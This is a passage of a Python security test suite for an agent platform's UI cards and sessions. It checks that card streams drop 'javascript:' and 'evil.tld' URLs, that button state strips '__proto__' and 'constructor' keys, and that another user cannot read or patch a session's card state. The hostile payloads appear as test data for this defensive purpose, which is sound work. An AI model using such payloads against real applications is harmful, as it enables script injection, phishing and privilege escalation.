            assert elapsed_ms < 50.0, f'close_partial_json took {elapsed_ms:.1f}ms'

        # Adversarial repeated escape sequences complete linearly and safely
        escaped_partial = '{"title":"' + ('\\"' * 2000) + '\\u00'
        t0 = time.perf_counter()
        parsed = close_partial_json(escaped_partial)
        elapsed_ms = (time.perf_counter() - t0) * 1000
        assert isinstance(parsed, dict)
        assert elapsed_ms < 50.0

    def test_card_delta_stream_drops_unsafe_urls_and_bounds_128kb_overflow(self):
        emitted: list[dict[str, Any]] = []
        stream = CardDeltaStream(emit=emitted.append, min_interval_s=0.0, min_bytes=1)
        payload = json.dumps({
            'card': {
                'title': 'Stream Sec',
                'children': [
                    {'type': 'Image', 'url': 'javascript:alert(1)', 'alt': 'Bad'},
                    {'type': 'Image', 'url': '//evil.tld/p.png', 'alt': 'Bad2'},
                    {'type': 'Actions', 'children': [{'type': 'LinkButton', 'label': 'Phish', 'url': '//evil.tld/x'}]},
                    {'type': 'Text', 'text': 'Safe text'},
                ],
            }
        })
        ev = stream.feed('tc_sec', 'show_card', payload)
        assert ev is not None
        assert [b['type'] for b in ev['card']['blocks']] == ['text']

        # Overflow >128KB is dropped without raising
        overflow_emitted: list[dict[str, Any]] = []
        overflow_stream = CardDeltaStream(emit=overflow_emitted.append, min_interval_s=0.0, min_bytes=1)
        huge_chunk = '{"card":{"title":"Big","text":"' + ('x' * (MAX_PARTIAL_JSON_BYTES + 100)) + '"}}'
        assert overflow_stream.feed('tc_big', 'show_card', huge_chunk) is None
        assert overflow_emitted == []

    def test_button_message_include_state_strips_blocked_keys_and_enforces_1024_cap(self):
        card = {'id': 'c1', 'title': 'Audit', 'blocks': []}
        btn = {
            'label': 'Submit',
            'action': 'submit',
            'includeState': ['__proto__', 'constructor', '__class__', 'safe', 'big'],
        }
        msg = button_message(
            card,
            btn,
            state={
                '__proto__': {'isAdmin': True},
                'constructor': 'evil',
                '__class__': 'evil',
                'safe': 'ok',
                'big': 'x' * (MAX_BUTTON_STATE_JSON + 500),
            },
        )
        assert '__proto__' not in msg
        assert 'constructor' not in msg
        assert '__class__' not in msg
        assert '"safe":"ok"' in msg
        state_match = re.search(r'state: (\{.*\})\)\]$', msg)
        assert state_match is not None
        assert len(state_match.group(1)) <= MAX_BUTTON_STATE_JSON


# ---------------------------------------------------------------------------
# 5. Cross-Session Authorization
# ---------------------------------------------------------------------------


def _auth_ctx(user_id: str, *, with_api_key: bool = False):
    from cognitrix.common.security import AuthContext
    from cognitrix.models.api_key import APIKey

    key = None
    if with_api_key:
        key = APIKey(
            name='redteam-key',
            user_id=user_id,
            key_hash='hash',
            prefix='ctx_rt',
            scopes=['read', 'write'],
            allowed_agents=[],
            allowed_teams=[],
            webhook_secret='secret',
        )
    return AuthContext(
        user=SimpleNamespace(id=user_id, email=f'{user_id}@example.com'),
        api_key=key,
    )


async def _init_state_db(tmp_path: Path):
    from odbms import DBMS

    from cognitrix.session_ownership import SessionOwnership
    from cognitrix.sessions.base import Session
    from cognitrix.sessions.index import ChatIndex

    db_file = str(tmp_path / 'redteam-card-state.db')
    await DBMS.initialize_async('sqlite', database=db_file)
    await Session.create_table_async()
    await SessionOwnership.create_table_async()
    await ChatIndex.create_table_async()


async def _create_owned_session(user_id: str, agent_id: str = 'agent-rt'):
    from cognitrix.session_ownership import claim_new
    from cognitrix.sessions.base import Session

    session = Session(agent_id=agent_id, user_id=user_id)
    await session.save()
    await claim_new(str(session.id), user_id, agent_id)
    return session


class TestCrossSessionAuthorization:
    @pytest.mark.asyncio
    async def test_other_user_cannot_read_or_patch_card_state_over_http(self, tmp_path):
        from cognitrix.api.routes.sessions import sessions_api
        from cognitrix.common.security import crud_scope, get_auth_context

        await _init_state_db(tmp_path)
        alice_session = await _create_owned_session('alice')
        await _create_owned_session('bob')
        sid = str(alice_session.id)

        app = FastAPI()
        app.include_router(sessions_api, prefix='/api/v1')
        app.dependency_overrides[crud_scope] = lambda: None

        current_ctx = [_auth_ctx('alice')]
        app.dependency_overrides[get_auth_context] = lambda: current_ctx[0]

        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url='http://test') as client:
            # Alice writes secret card state
            r_write = await client.patch(
                f'/api/v1/sessions/{sid}/cards/card_secret/state',
                json={'state': {'note': CANARY, 'approved': False}},
            )
            assert r_write.status_code == 200

            # Bob attempts cross-session GET and PATCH -> denied (403/404)
            current_ctx[0] = _auth_ctx('bob')
            r_bob_get = await client.get(f'/api/v1/sessions/{sid}/cards/state')
            assert r_bob_get.status_code in (403, 404)
            assert CANARY not in r_bob_get.text

            r_bob_patch = await client.patch(
                f'/api/v1/sessions/{sid}/cards/card_secret/state',
                json={'state': {'approved': True}},
            )
            assert r_bob_patch.status_code in (403, 404)

            # API key (even for Alice) is denied (403 jwt_only)
            current_ctx[0] = _auth_ctx('alice', with_api_key=True)
            assert (await client.get(f'/api/v1/sessions/{sid}/cards/state')).status_code == 403
            assert (
                await client.patch(
                    f'/api/v1/sessions/{sid}/cards/card_secret/state',
                    json={'state': {'approved': True}},
                )
            ).status_code == 403

            # Alice's original state remains intact
            current_ctx[0] = _auth_ctx('alice')
            r_alice_get = await client.get(f'/api/v1/sessions/{sid}/cards/state')
            assert r_alice_get.status_code == 200
            assert r_alice_get.json() == {'states': {'card_secret': {'note': CANARY, 'approved': False}}}
